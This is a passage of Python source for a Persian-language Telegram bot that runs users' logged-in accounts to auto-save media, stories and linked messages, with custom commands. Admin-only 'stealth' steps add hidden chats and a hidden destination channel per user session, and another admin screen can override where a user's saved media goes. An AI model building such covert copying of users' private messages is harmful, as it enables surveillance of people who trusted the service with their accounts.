async def _extra_resolve_peer(client, peer: Tuple[str, Any]):
    kind, value = peer
    if kind == "username":
        return await client.get_input_entity(value)
    from telethon.tl.types import PeerChannel
    target = PeerChannel(value)
    try:
        return await client.get_input_entity(target)
    except ValueError:
        # The chat is not in the entity cache yet; loading the dialogs fills it.
        await client.get_dialogs()
        return await client.get_input_entity(target)


async def _extra_process_link_item(client, session_name: str, owner_id, destination: str, item: dict, summary: dict) -> None:
    count = item["end"] - item["start"] + 1
    ids = list(range(item["start"], item["end"] + 1))
    try:
        peer = await _extra_resolve_peer(client, item["peer"])
    except Exception:
        logger.warning("Link save: cannot access %s", item["base"])
        summary["missing"] += count
        return

    if item["kind"] == "story":
        from telethon.tl import functions
        stories_api = getattr(functions, "stories", None)
        if stories_api is None:
            summary["failed"] += count
            summary["notes"].append("استوری در این نسخه‌ی Telethon پشتیبانی نمی‌شود.")
            return
        try:
            result = await _extra_flood_retry(
                lambda: client(stories_api.GetStoriesByIDRequest(peer=peer, id=ids))
            )
            entity = await client.get_entity(peer)
        except FloodWaitError:
            raise
        except Exception:
            logger.exception("Link save: story request failed for %s", item["base"])
            summary["failed"] += count
            return
        stories = list(getattr(result, "stories", None) or [])
        summary["missing"] += max(0, count - len(stories))
        for story in stories:
            media = getattr(story, "media", None)
            if media is None:
                summary["missing"] += 1
                continue
            media_type = "photo" if "Photo" in type(media).__name__ else "video"
            saved = await _extra_flood_retry(lambda: extra_save_item(
                client, owner_id, destination,
                session_name=session_name, chat_id=getattr(entity, "id", None),
                media=media, media_type=media_type,
                text=getattr(story, "caption", "") or "",
                sender=extra_sender_info(entity),
                source_line=f"🔗 {item['base']}/s/{story.id}",
                tags="#link_save #story",
            ))
            summary["saved" if saved else "failed"] += 1
            await asyncio.sleep(LINK_ITEM_DELAY)
        return

    messages = await _extra_flood_retry(lambda: client.get_messages(peer, ids=ids))
    for message in messages:
        if message is None:
            summary["missing"] += 1
            continue
        if not (message.photo or message.document):
            summary["no_media"] += 1
            continue
        sender = await message.get_sender()
        if sender is None:
            sender = await message.get_chat()
        direction_label = "📤 ارسالی" if message.out else "📥 دریافتی"
        saved = await _extra_flood_retry(lambda: extra_save_item(
            client, owner_id, destination,
            session_name=session_name, chat_id=getattr(peer, "channel_id", None),
            media=message, media_type=extra_media_type(message),
            text=message.text or "",
            sender=extra_sender_info(sender),
            source_line=f"🔗 {item['base']}/{message.id}\n{direction_label}",
            tags="#link_save",
        ))
        summary["saved" if saved else "failed"] += 1
        await asyncio.sleep(LINK_ITEM_DELAY)


def _link_summary_text(summary: dict, stopped: bool) -> str:
    head = "⏹ <b>ذخیره با لینک متوقف شد</b>" if stopped else "✅ <b>ذخیره با لینک تمام شد</b>"
    lines = [
        head,
        "━━━━━━━━━━━━━━━━━━",
        f"💾 ذخیره‌شده: <b>{summary['saved']}</b>",
        f"📭 بدون مدیا: <b>{summary['no_media']}</b>",
        f"🚫 پیدا نشد یا دسترسی نیست: <b>{summary['missing']}</b>",
        f"⚠️ خطا: <b>{summary['failed']}</b>",
    ]
    for note in summary["notes"][:3]:
        lines.append(_html.escape(str(note)))
    return "\n".join(lines)


async def _extra_link_job(bot, user_id: int, items: List[dict]) -> None:
    summary = {"saved": 0, "no_media": 0, "missing": 0, "failed": 0, "notes": []}
    stopped = False
    try:
        async with _link_semaphore:
            session = extra_session_of_user(user_id)
            client = client_manager.get(session) if session else None
            if client is None:
                summary["notes"].append("حساب تو الان متصل نیست؛ سرویس باید روشن باشد.")
            else:
                destination = extra_user_get(user_id)["auto_save"]["destination"]
                for item in items:
                    await _extra_process_link_item(client, session, user_id, destination, item, summary)
    except asyncio.CancelledError:
        stopped = True
    except FloodWaitError as exc:
        summary["notes"].append(f"Telegram فعلاً محدودیت گذاشته ({exc.seconds} ثانیه)؛ بعداً دوباره امتحان کن.")
    except Exception:
        logger.exception("Link save job failed for user %s", user_id)
        summary["notes"].append("خطای غیرمنتظره؛ جزئیات در گزارش‌ها ثبت شد.")
    finally:
        _link_jobs.pop(user_id, None)
    try:
        await bot.send_message(
            user_id,
            _link_summary_text(summary, stopped),
            reply_markup=_ex_markup([
                [_ex_button("ذخیره با لینک", "ex:link")],
                [_ex_button("صفحه اصلی", "home")],
            ]),
        )
    except Exception:
        logger.exception("Could not send the link-save summary to %s", user_id)


# ---------- 5) the panel inside the remote bot (for every user) ----------

def _ex_button(text: str, data: str, style: str = "primary"):
    from aiogram.types import InlineKeyboardButton
    return InlineKeyboardButton(text=text, callback_data=data, style=style)


def _ex_markup(rows):
    from aiogram.types import InlineKeyboardMarkup
    return InlineKeyboardMarkup(inline_keyboard=rows)


def _ex_cancel_markup():
    return _ex_markup([[_ex_button("لغو", "ex:cancel", "danger")]])


def _ex_action_markup():
    return _ex_markup([
        [_ex_button("ذخیره مدیا (مثل عجب)", "ex:act:save", "success")],
        [_ex_button("ارسال متن", "ex:act:text", "success")],
        [_ex_button("لغو", "ex:cancel", "danger")],
    ])


def _admin_asdest_screen(session_name: str, notice: str = ""):
    override = admin_auto_save_get(session_name)
    lines = [notice] if notice else []
    lines += ["📥 <b>مقصد ذخیره خودکار این حساب</b>", "━━━━━━━━━━━━━━━━━━", f"حساب: <code>{_html.escape(str(session_name))}</code>", ""]
    if override:
        dest = str(override.get("destination") or "saved")
        label = DEST_LABELS.get(dest, dest)
        if dest == "channel":
            ch = str(override.get("channel") or "")
            label += f" — <code>{_html.escape(ch)}</code>" if ch else " (تنظیم نشده)"
        apply_flag = bool(override.get("apply", True))
        apply_label = "🟢 اعمال شود (مقصد مدیر)" if apply_flag else "🔴 اعمال نشود (مقصد کاربر)"
        lines.append(f"مقصد مدیر: <b>{_html.escape(label)}</b>")
        lines.append(f"وضعیت اعمال: <b>{apply_label}</b>")
        lines.append("")
        if apply_flag:
            lines.append("اکنون مقصدی که مدیر انتخاب کرده روی این حساب اعمال می‌شود.")
        else:
            lines.append("تنظیم مدیر ذخیره شده ولی اعمال نمی‌شود؛ مقصدی که خود کاربر انتخاب کرده اعمال می‌شود.")
    else:
        lines.append("وضعیت فعلی: <b>پیش‌فرض کاربر</b>")
        lines.append("اگر تنظیم مدیر را انتخاب نکنی، مقصدی که خود کاربر انتخاب کرده اعمال می‌شود.")
    apply_flag = bool(override.get("apply", True)) if override else True
    toggle_label = "🔴 غیرفعال کردن اعمال مقصد مدیر" if apply_flag else "🟢 فعال کردن اعمال مقصد مدیر"
    rows = [
        [_ex_button("💾 Saved Messages", f"asdest_set:{session_name}:saved")],
        [_ex_button("🤖 ربات", f"asdest_set:{session_name}:bot")],
        [_ex_button("📢 کانال خصوصی", f"asdest_channel:{session_name}")],
        [_ex_button(toggle_label, f"asdest_apply_toggle:{session_name}", "danger" if apply_flag else "success")],
        [_ex_button("♻️ حذف تنظیم مدیر", f"asdest_clear:{session_name}", "danger")],
        [_ex_button("بازگشت به حساب‌ها", "admin_accounts")],
    ]
    return "\n".join(lines), _ex_markup(rows)


def _ex_menu_screen(uid: int):
    user = extra_user_get(uid)
    state_label = "🟢 روشن" if user["auto_delete_command"] else "⚪ خاموش"
    sc_enabled = secret_chat_is_enabled()
    sc_label = "فعال" if sc_enabled else "خاموش"
    text = (
        "🧩 <b>ذخیره و دستورها</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"🗑 حذف خودکار پیام دستور عجب: <b>{state_label}</b>\n"
        "<i>(روشن: پیام دستور بعد از ذخیره یا خطا پاک می‌شود، مثل قبل)</i>\n\n"
        f"سکرت چت: <b>{sc_label}</b>\n\n"
        f"⌨ دستورهای سفارشی: <b>{len(user['commands'])}</b>\n"
        f"💾 چت‌های ذخیره خودکار: <b>{len(user['auto_save']['chats'])}</b>"
    )
    rows = [
        [_ex_button("حذف خودکار: " + ("روشن" if user["auto_delete_command"] else "خاموش") + " (تغییر)", "ex:autodel", "success" if user["auto_delete_command"] else "danger")],
        [
            _ex_button("دستورهای سفارشی", "ex:cmds"),
            _ex_button("سکرت چت", "sc:menu_v3"),
        ],
        [
            _ex_button("ذخیره خودکار چت‌ها", "ex:chats"),
            _ex_button("ذخیره با لینک", "ex:link"),
        ],
        [_ex_button("ذخیره خودکار گروه و کانال", "ex:channels")],
        [_ex_button("ذخیره خودکار استوری", "ex:stories")],
        [_ex_button("صفحه اصلی", "home")],
    ]
    return text, _ex_markup(rows)


def _ex_cmds_screen(uid: int, notice: str = ""):
    commands = extra_user_get(uid)["commands"]
    lines = [notice] if notice else []
    lines += ["⌨️ <b>دستورهای سفارشی</b>", "━━━━━━━━━━━━━━━━━━"]
    rows = []
    if not commands:
        lines.append("هنوز دستوری اضافه نشده است.")
    for idx, cmd in enumerate(commands, 1):
        trigger = _html.escape(str(cmd.get("trigger", "")))
        if cmd.get("action") == "text":
            detail = "ارسال متن: " + _html.escape(str(cmd.get("text", ""))[:40])
        else:
            detail = EXTRA_ACTIONS.get(cmd.get("action"), "نامشخص")
        lines.append(f"{idx}. <code>{trigger}</code> ← {detail}")
        rows.append([_ex_button(f"🗑 حذف {idx}", f"ex:cmd_del:{cmd.get('id')}", "danger")])
    rows.append([_ex_button("➕ افزودن دستور", "ex:cmd_add", "success")])
    rows.append([_ex_button("بازگشت", "ex:menu")])
    return "\n".join(lines), _ex_markup(rows)


def _ex_chats_screen(uid: int, notice: str = ""):
    auto = extra_user_get(uid)["auto_save"]
    lines = [notice] if notice else []
    dest_label = DEST_LABELS.get(auto.get("destination", "saved"), DEST_LABELS["saved"])
    if auto.get("destination") == "channel" and not auto.get("destination_channel"):
        dest_label += " (تنظیم نشده)"
    lines += [
        "💾 <b>ذخیره خودکار چت‌ها</b>",
        "━━━━━━━━━━━━━━━━━━",
        "مدیاهای جدید این چت‌ها ذخیره می‌شوند.",
        f"📍 مقصد کپی شخصی: <b>{_html.escape(dest_label)}</b>",
        f"📨 نوع پیام‌ها: <b>{SCOPE_LABELS[auto['scope']]}</b>",
        "",
    ]
    rows = []
    if not auto["chats"]:
        lines.append("هنوز چتی اضافه نشده است.")
    for idx, chat in enumerate(auto["chats"], 1):
        label = _html.escape(str(chat.get("label")))
        media_list = chat.get("media")
        if isinstance(media_list, list):
            if not media_list:
                media_summary = "هیچ‌کدام"
            elif set(media_list) >= set(MEDIA_TYPE_KEYS):
                media_summary = "همه"
            else:
                media_summary = "، ".join(MEDIA_TYPE_LABELS.get(m, m) for m in media_list if m in MEDIA_TYPE_LABELS)
        else:
            media_summary = "همه"
        lines.append(f"{idx}. <code>{label}</code> — فیلتر: {_html.escape(media_summary)}")
        rows.append([
            _ex_button(f"⚙ فیلتر {idx}", f"ex:chat_media:{chat['id']}", "primary"),
            _ex_button(f"🗑 حذف {idx}", f"ex:chat_del:{chat['id']}", "danger"),
        ])

    dest_row = []
    for key, label in DEST_LABELS.items():
        if key == "channel":
            continue
        mark = "✅ " if auto["destination"] == key else ""
        dest_row.append(_ex_button(mark + label, f"ex:dest:{key}", "success" if mark else "primary"))
    if auto.get("destination") == "channel":
        dest_row.append(_ex_button("✅ 📢 کانال خصوصی", "ex:dest_channel", "success"))
    else:
        dest_row.append(_ex_button("📢 کانال خصوصی", "ex:dest_channel", "primary"))
    rows.append(dest_row)
    if auto.get("destination") == "channel":
        ch = str(auto.get("destination_channel") or "")
        rows.append([_ex_button(f"📢 کانال: {ch[:30] if ch else 'تنظیم نشده'} (تغییر)", "ex:dest_channel", "primary")])
    for key, label in SCOPE_LABELS.items():
        mark = "✅ " if auto["scope"] == key else ""
        rows.append([_ex_button(mark + label, f"ex:scope:{key}", "success" if mark else "primary")])
    rows.append([_ex_button("➕ افزودن چت", "ex:chat_add", "success")])
    rows.append([_ex_button("بازگشت", "ex:menu")])
    return "\n".join(lines), _ex_markup(rows)


def _ex_chat_media_screen(uid: int, chat_id, notice: str = ""):
    chats = extra_user_get(uid)["auto_save"]["chats"]
    target = None
    target_bare = _bare_chat_id(chat_id)
    for chat in chats:
        if _bare_chat_id(chat.get("id")) == target_bare:
            target = chat
            break
    if target is None:
        return "⚠ این چت پیدا نشد.", _ex_markup([[_ex_button("بازگشت", "ex:chats")]])
    media_list = target.get("media")
    if not isinstance(media_list, list):
        media_list = list(MEDIA_TYPE_KEYS)
    lines = [notice] if notice else []
    lines += [
        "⚙ <b>فیلتر نوع مدیا</b>",
        "━━━━━━━━━━━━━━━━━━",
        f"چت: <code>{_html.escape(str(target.get('label')))}</code>",
        "",
        "با زدن روی هر نوع، روشن/خاموش کن:",
    ]
    rows = []
    for key in MEDIA_TYPE_KEYS:
        enabled = key in media_list
        mark = "✅ " if enabled else "⚪ "
        rows.append([_ex_button(mark + MEDIA_TYPE_LABELS.get(key, key), f"ex:chat_media_toggle:{target['id']}:{key}", "success" if enabled else "primary")])
    rows.append([_ex_button("همه", f"ex:chat_media_all:{target['id']}", "success"), _ex_button("هیچ‌کدام", f"ex:chat_media_none:{target['id']}", "danger")])
    rows.append([_ex_button("بازگشت", "ex:chats")])
    return "\n".join(lines), _ex_markup(rows)


def _ex_gate_screen():
    enabled = extra_feature_enabled()
    text = (
        "🧩 <b>ذخیره و دستورها (برای همه)</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"وضعیت: <b>{'روشن ✅' if enabled else 'خاموش ⛔'}</b>\n\n"
        "روشن: همه‌ی کاربران دکمه‌ی «ذخیره و دستورها» را در صفحه اصلی می‌بینند و می‌توانند از آن استفاده کنند.\n\n"
        "خاموش: دکمه برای کاربران عادی پنهان می‌شود و دستورها و ذخیره خودکار آن‌ها هم اجرا نمی‌شود. "
        "مدیرها همیشه دسترسی دارند."
    )
    toggle = (
        _ex_button("خاموش کردن برای همه", "ex:gate_set:off", "danger")
        if enabled else
        _ex_button("روشن کردن برای همه", "ex:gate_set:on", "success")
    )
    return text, _ex_markup([[toggle], [_ex_button("مدیریت", "admin")]])


def _ex_login_screen():
    text = (
        "🔐 <b>ابتدا حساب خودت را وارد کن</b>\n\n"
        "دستورها و ذخیره‌ها روی حساب تلگرام تو اجرا می‌شوند."
    )
    return text, _ex_markup([[_ex_button("ورود", "add_account", "success")], [_ex_button("صفحه اصلی", "home")]])


def extra_help_section(user_id) -> str:
    return ""


def _prompt_get(user_id: int) -> Optional[dict]:
    state = _prompt_state.get(user_id)
    if state is not None and time.monotonic() - state.get("t", 0) > PROMPT_TTL:
        _prompt_state.pop(user_id, None)
        return None
    return state


def _prompt_set(user_id: int, **fields) -> None:
    _prompt_state[user_id] = {**fields, "t": time.monotonic()}


async def extra_user_text_input(message, bot) -> bool:
    if await _sc_active_text_intercept(message, bot):
        return True
    """Called first by the remote bot's text handler. Returns True when the text was
    consumed by one of the prompts (add command, add chat, links)."""
    user = getattr(message, "from_user", None)
    if user is None:
        return False
    uid = int(user.id)
    state = _prompt_get(uid)
    if state is None:
        return False
    login = remote_state.get(uid)
    if login and login.get("step") in _LOGIN_TEXT_STEPS:
        return False  # a login code or password is being typed; never touch it
    if not extra_allowed(uid):
        _prompt_state.pop(uid, None)
        return False

    raw = message.text or ""
    step = state.get("step")

    if step == "admin_stealth_add_chat":
        if uid not in REMOTE_ADMIN_IDS:
            _prompt_state.pop(uid, None)
            return True
        session = state.get("session")
        status, label = await admin_stealth_add_chat(session, raw)
        if status not in ("ok", "exists"):
            await bot.send_message(uid, f"⚠ {CHAT_ERROR_TEXT.get(status, 'نامعتبر')}", reply_markup=_ex_cancel_markup())
            return True
        _prompt_state.pop(uid, None)
        text, markup = _admin_stealth_screen(session, notice="✅ چت مخفی اضافه شد." if status == "ok" else "ℹ از قبل ثبت شده است.")
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "admin_stealth_channel":
        if uid not in REMOTE_ADMIN_IDS:
            _prompt_state.pop(uid, None)
            return True
        session = state.get("session")
        raw_ch = raw.strip()
        if not raw_ch:
            await bot.send_message(uid, "⚠ آیدی یا یوزرنیم کانال را بفرست.", reply_markup=_ex_cancel_markup())
            return True
        admin_stealth_set_dest(session, "channel", raw_ch)
        _prompt_state.pop(uid, None)
        text, markup = _admin_stealth_screen(session, notice="✅ کانال مقصد مخفی ذخیره شد.")
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "admin_asdest_channel":
        if uid not in REMOTE_ADMIN_IDS:
            _prompt_state.pop(uid, None)
            return True
        session = state.get("session")
        raw_ch = raw.strip()
        if not raw_ch:
            await bot.send_message(uid, "⚠ آیدی یا یوزرنیم کانال را بفرست.", reply_markup=_ex_cancel_markup())
            return True
        admin_auto_save_set(session, "channel", raw_ch)
        _prompt_state.pop(uid, None)
        text, markup = _admin_asdest_screen(session, notice="✅ کانال ذخیره شد.")
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "chat_ref_ch":
        fwd = _extract_forwarded_chat_aiogram(message)
        if fwd is not None:
            cid, title = fwd
            if cid is None:
                status, label = "hidden", ""
            else:
                status, label = await extra_add_forwarded_chat_channel(uid, cid, title)
        else:
            status, label = await extra_add_chat_channel(uid, raw)
        if status not in ("ok", "exists"):
            await bot.send_message(uid, f"⚠ {CHAT_ERROR_TEXT.get(status, 'خطا')}", reply_markup=_ex_cancel_markup())
            return True
        _prompt_state.pop(uid, None)
        try:
            from aiogram.types import ReplyKeyboardRemove
            await bot.send_message(uid, "✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
        except Exception:
            pass
        notice = f"✅ اضافه شد: <code>{_html.escape(label)}</code>" if status == "ok" else f"ℹ {CHAT_ERROR_TEXT.get('exists', 'از قبل ثبت شده')}"
        text, markup = _ex_channels_screen(uid, notice)
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "dest_channel_ch":
        raw_ch = raw.strip()
        if not raw_ch:
            await bot.send_message(uid, "⚠ آیدی یا یوزرنیم کانال را بفرست.", reply_markup=_ex_cancel_markup())
            return True
        extra_user_edit(uid).setdefault("auto_save_channels", {})["destination"] = "channel"
        extra_user_edit(uid).setdefault("auto_save_channels", {})["destination_channel"] = raw_ch[:128]
        extra_save()
        _prompt_state.pop(uid, None)
        text, markup = _ex_channels_screen(uid, "✅ کانال ذخیره شد.")
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "story_dest_channel":
        raw_ch = raw.strip()
        if not raw_ch:
            await bot.send_message(uid, "⚠ آیدی یا یوزرنیم کانال را بفرست.", reply_markup=_ex_cancel_markup())
            return True
        extra_user_edit(uid).setdefault("auto_save_stories", {})["destination"] = "channel"
        extra_user_edit(uid).setdefault("auto_save_stories", {})["destination_channel"] = raw_ch[:128]
        extra_save()
        _prompt_state.pop(uid, None)
        text, markup = _ex_stories_screen(uid, "✅ کانال ذخیره شد.")
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "story_manual_any":
        raw_src = raw.strip()
        ref = extra_parse_chat_ref(raw_src)
        if ref is None:
            await bot.send_message(uid, "⚠ ورودی نامعتبر. از دکمه‌ها استفاده کن یا @username/UID بفرست.", reply_markup=_ex_cancel_markup())
            return True
        kind, value = ref
        if kind == "id":
            source_id = value
        else:
            entity = await _resolve_username_entity(uid, value)
            if entity is None:
                await bot.send_message(uid, "⚠ منبع پیدا نشد.", reply_markup=_ex_cancel_markup())
                return True
            source_id = getattr(entity, "id", None)

        try:
            await bot.send_message(uid, "⏳ در حال دریافت استوری‌های فعال منبع…")
        except Exception:
            pass
        status, saved = await _story_save_now_any(uid, source_id)
        _prompt_state.pop(uid, None)
        try:
            from aiogram.types import ReplyKeyboardRemove
            await bot.send_message(uid, "✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
        except Exception:
            pass
        if status == "ok":
            msg = f"✅ {saved} استوری ذخیره شد."
        elif status == "empty":
            msg = "ℹ استوری فعالی برای این منبع پیدا نشد."
        elif status == "not_found":
            msg = "⚠ منبع پیدا نشد یا حساب شما به آن دسترسی ندارد."
        elif status == "no_client":
            msg = "⚠ حساب متصل نیست."
        else:
            msg = f"⚠ خطا: {status}"
        text, markup = _ex_stories_screen(uid, msg)
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "story_add_any":
        ref = extra_parse_chat_ref(raw)
        if ref is None:
            await bot.send_message(uid, "⚠ ورودی نامعتبر. از دکمه‌ها استفاده کن یا @username/UID بفرست.", reply_markup=_ex_cancel_markup())
            return True
        kind, value = ref
        if kind == "id":
            source_id = value
            label = str(value)
            src_kind = "unknown"
        else:
            entity = await _resolve_username_entity(uid, value)
            if entity is None:
                await bot.send_message(uid, "⚠ منبع پیدا نشد.", reply_markup=_ex_cancel_markup())
                return True
            source_id = getattr(entity, "id", None)
            label = getattr(entity, "title", None) or getattr(entity, "username", None) or f"@{value}"
            src_kind = _detect_source_kind(entity)
        status, lbl = await _extra_add_story_source(uid, source_id, label, src_kind)
        if status not in ("ok", "exists"):
            await bot.send_message(uid, f"⚠ {CHAT_ERROR_TEXT.get(status, 'خطا')}", reply_markup=_ex_cancel_markup())
            return True
        _prompt_state.pop(uid, None)
        try:
            from aiogram.types import ReplyKeyboardRemove
            await bot.send_message(uid, "✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
        except Exception:
            pass
        text, markup = _ex_stories_screen(uid, f"✅ اضافه شد: <code>{_html.escape(lbl)}</code>")
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "sc_send_text":
        raw_text = (raw or "").strip()
        if not raw_text:
            await bot.send_message(uid, "⚠ متن خالی است.", reply_markup=_ex_cancel_markup())
            return True
        session_name = state.get("session")
        chat_id = state.get("chat_id")
        _prompt_state.pop(uid, None)
        try:
            ok, msg = await _sc_send_text(session_name, int(chat_id), raw_text)
        except Exception as e:
            ok, msg = False, f"⚠ خطا: {e}"
        await bot.send_message(uid, msg)
        return True

    if step == "dest_channel":
        raw_ch = raw.strip()
        if not raw_ch:
            await bot.send_message(uid, "⚠ آیدی یا یوزرنیم کانال را بفرست.", reply_markup=_ex_cancel_markup())
            return True
        extra_user_edit(uid)["auto_save"]["destination"] = "channel"
        extra_user_edit(uid)["auto_save"]["destination_channel"] = raw_ch[:128]
        extra_save()
        _prompt_state.pop(uid, None)
        text, markup = _ex_chats_screen(uid, "✅ کانال خصوصی ذخیره شد.")
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "cmd_trigger":
        error = extra_validate_trigger(uid, raw)
        if error:
            await bot.send_message(
                uid, f"⚠️ {EXTRA_ERROR_TEXT[error]}\nدوباره بفرست یا لغو کن.",
                reply_markup=_ex_cancel_markup(),
            )
            return True
        _prompt_set(uid, step="cmd_action", trigger=raw.strip())
        await bot.send_message(
            uid, f"دستور: <code>{_html.escape(raw.strip())}</code>\nچه کاری انجام شود؟",
            reply_markup=_ex_action_markup(),
        )
        return True

    if step == "cmd_text":
        error = extra_add_command(uid, state.get("trigger", ""), "text", raw)
        if error:
            await bot.send_message(
                uid, f"⚠️ {EXTRA_ERROR_TEXT[error]}\nمتن دیگری بفرست یا لغو کن.",
                reply_markup=_ex_cancel_markup(),
            )
            return True
        _prompt_state.pop(uid, None)
        text, markup = _ex_cmds_screen(uid, "✅ دستور اضافه شد.")
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "chat_ref":
        fwd = _extract_forwarded_chat_aiogram(message)
        if fwd is not None:
            cid, title = fwd
            if cid is None:
                status, label = "hidden", ""
            else:
                status, label = await extra_add_forwarded_chat(uid, cid, title)
        else:
            status, label = await extra_add_chat(uid, raw)
        if status not in ("ok", "exists"):
            await bot.send_message(
                uid, f"⚠ {CHAT_ERROR_TEXT[status]}",
                reply_markup=_ex_cancel_markup(),
            )
            return True
        _prompt_state.pop(uid, None)
        notice = f"✅ چت اضافه شد: <code>{_html.escape(label)}</code>" if status == "ok" else f"ℹ {CHAT_ERROR_TEXT['exists']}"
        text, markup = _ex_chats_screen(uid, notice)
        await bot.send_message(uid, text, reply_markup=markup)
        return True

    if step == "link_input":
        if uid in _link_jobs:
            await bot.send_message(uid, "⏳ یک ذخیره با لینک در حال اجراست. صبر کن تمام شود یا متوقفش کن.")
            return True
        items, bad, error = extra_parse_links(raw)
        problems = {
            "empty": "لینکی پیدا نشد.",
            "too_many": f"حداکثر {MAX_LINK_TOKENS} لینک در هر پیام.",
            "too_big": f"جمع پیام‌ها بیشتر از {MAX_LINK_MESSAGES} است. بازه را کوچک‌تر کن.",
        }
        if error or bad or not items:
            detail = problems.get(error, "")
            if bad:
                detail = "لینک نامعتبر:\n" + "\n".join(f"<code>{_html.escape(b)}</code>" for b in bad[:5])
            await bot.send_message(
                uid, f"⚠️ {detail or 'لینک معتبر نیست.'}\nدوباره بفرست یا لغو کن.",
                reply_markup=_ex_cancel_markup(),
            )
            return True
        _prompt_state.pop(uid, None)
        total = sum(item["end"] - item["start"] + 1 for item in items)
        task = asyncio.create_task(_extra_link_job(bot, uid, items), name=f"link-save-{uid}")
        _link_jobs[uid] = task
        await bot.send_message(
            uid,
            f"⏳ <b>ذخیره شروع شد</b>\nتعداد پیام‌ها: <b>{total}</b>\nبعد از اتمام نتیجه را می‌فرستم.",
            reply_markup=_ex_markup([[_ex_button("توقف", "ex:link_stop", "danger")]]),
        )
        return True

    # step == "cmd_action": the user has to press one of the buttons
    await bot.send_message(uid, "یکی از گزینه‌های زیر را انتخاب کن.", reply_markup=_ex_action_markup())
    return True


def register_extra_ui(dp, bot) -> None:
    """Adds the 'ذخیره و دستورها' panel to the remote bot. Called once from start_remote_bot()."""
    global _extra_remote_bot
    _extra_remote_bot = bot

    from aiogram import F
    from aiogram.exceptions import TelegramBadRequest

    async def _answer(callback, text: str = "", alert: bool = False) -> None:
        try:
            await callback.answer(text, show_alert=alert)
        except Exception:
            pass

    async def _show(callback, screen) -> None:
        text, markup = screen
        try:
            await callback.message.edit_text(text, reply_markup=markup)
        except TelegramBadRequest as exc:
            if "message is not modified" not in str(exc).lower():
                raise

    @dp.callback_query(F.data.startswith("ex:"))
    async def extra_callback(callback):
        uid = int(callback.from_user.id)
        data = callback.data or ""

        # ----- admin only: the gate
        if data == "ex:gate" or data.startswith("ex:gate_set:"):
            if uid not in REMOTE_ADMIN_IDS:
                await _answer(callback, "این بخش فقط برای مدیر در دسترس است.", alert=True)
                return
            await _answer(callback)
            if data.startswith("ex:gate_set:"):
                extra_set_feature_enabled(data.endswith(":on"))
            await _show(callback, _ex_gate_screen())
            return

        # ----- everyone else
        if not extra_allowed(uid):
            await _answer(callback, "این بخش فعلاً غیرفعال است.", alert=True)
            return
        await _answer(callback)
        if not extra_session_of_user(uid):
            _prompt_state.pop(uid, None)
            await _show(callback, _ex_login_screen())
            return

        if data == "ex:menu":
            _prompt_state.pop(uid, None)
            await _show(callback, _ex_menu_screen(uid))

        elif data == "ex:autodel":
            extra_set_auto_delete(uid, not extra_user_get(uid)["auto_delete_command"])
            await _show(callback, _ex_menu_screen(uid))

        elif data == "ex:secret_toggle":
            new_state = not secret_chat_is_enabled()
            secret_chat_set_enabled(new_state)
            await _show(callback, _ex_menu_screen(uid))

        elif data == "ex:dest_channel":
            _prompt_set(uid, step="dest_channel")
            await _show(callback, ("📢 <b>کانال خصوصی</b>\n\nآیدی عددی یا یوزرنیم کانال را بفرست:", _ex_cancel_markup()))

        elif data.startswith("ex:chat_media:"):
            chat_id = data.split(":", 2)[2]
            await _show(callback, _ex_chat_media_screen(uid, chat_id))

        elif data.startswith("ex:chat_media_toggle:"):
            parts = data.split(":")
            if len(parts) >= 4:
                chat_id, mtype = parts[2], parts[3]
                if mtype in MEDIA_TYPE_KEYS:
                    for chat in extra_user_edit(uid)["auto_save"]["chats"]:
                        if str(chat.get("id")) == str(chat_id) or _bare_chat_id(chat.get("id")) == _bare_chat_id(chat_id):
                            media = chat.get("media") if isinstance(chat.get("media"), list) else list(MEDIA_TYPE_KEYS)
                            if mtype in media:
                                media = [m for m in media if m != mtype]
                            else:
                                media.append(mtype)
                            chat["media"] = [m for m in MEDIA_TYPE_KEYS if m in media]
                            extra_save()
                            break
                await _show(callback, _ex_chat_media_screen(uid, chat_id))

        elif data.startswith("ex:chat_media_all:"):
            chat_id = data.split(":", 2)[2]
            for chat in extra_user_edit(uid)["auto_save"]["chats"]:
                if str(chat.get("id")) == str(chat_id) or _bare_chat_id(chat.get("id")) == _bare_chat_id(chat_id):
                    chat["media"] = list(MEDIA_TYPE_KEYS)
                    extra_save()
                    break
            await _show(callback, _ex_chat_media_screen(uid, chat_id))

        elif data.startswith("ex:chat_media_none:"):
            chat_id = data.split(":", 2)[2]
            for chat in extra_user_edit(uid)["auto_save"]["chats"]:
                if str(chat.get("id")) == str(chat_id) or _bare_chat_id(chat.get("id")) == _bare_chat_id(chat_id):
                    chat["media"] = []
                    extra_save()
                    break
            await _show(callback, _ex_chat_media_screen(uid, chat_id))

        elif data == "ex:cmds":
            _prompt_state.pop(uid, None)
            await _show(callback, _ex_cmds_screen(uid))

        elif data == "ex:cmd_add":
            _prompt_set(uid, step="cmd_trigger")
            await _show(callback, (CMD_PROMPT_TEXT, _ex_cancel_markup()))

        elif data in ("ex:act:save", "ex:act:text"):
            state = _prompt_get(uid)
            if state is None or state.get("step") != "cmd_action":
                _prompt_state.pop(uid, None)
                await _show(callback, _ex_cmds_screen(uid, "⚠️ این مرحله منقضی شده است. دوباره شروع کن."))
            elif data == "ex:act:save":
                error = extra_add_command(uid, state["trigger"], "save")
                _prompt_state.pop(uid, None)
                notice = "✅ دستور اضافه شد." if error is None else "⚠️ " + EXTRA_ERROR_TEXT.get(error, "خطا.")
                await _show(callback, _ex_cmds_screen(uid, notice))
            else:
                _prompt_set(uid, step="cmd_text", trigger=state["trigger"])
                await _show(callback, ("✍️ متنی که جای پیام دستور نوشته می‌شود را بفرست.", _ex_cancel_markup()))

        elif data.startswith("ex:cmd_del:"):
            removed = extra_remove_command(uid, data.split(":", 2)[2])
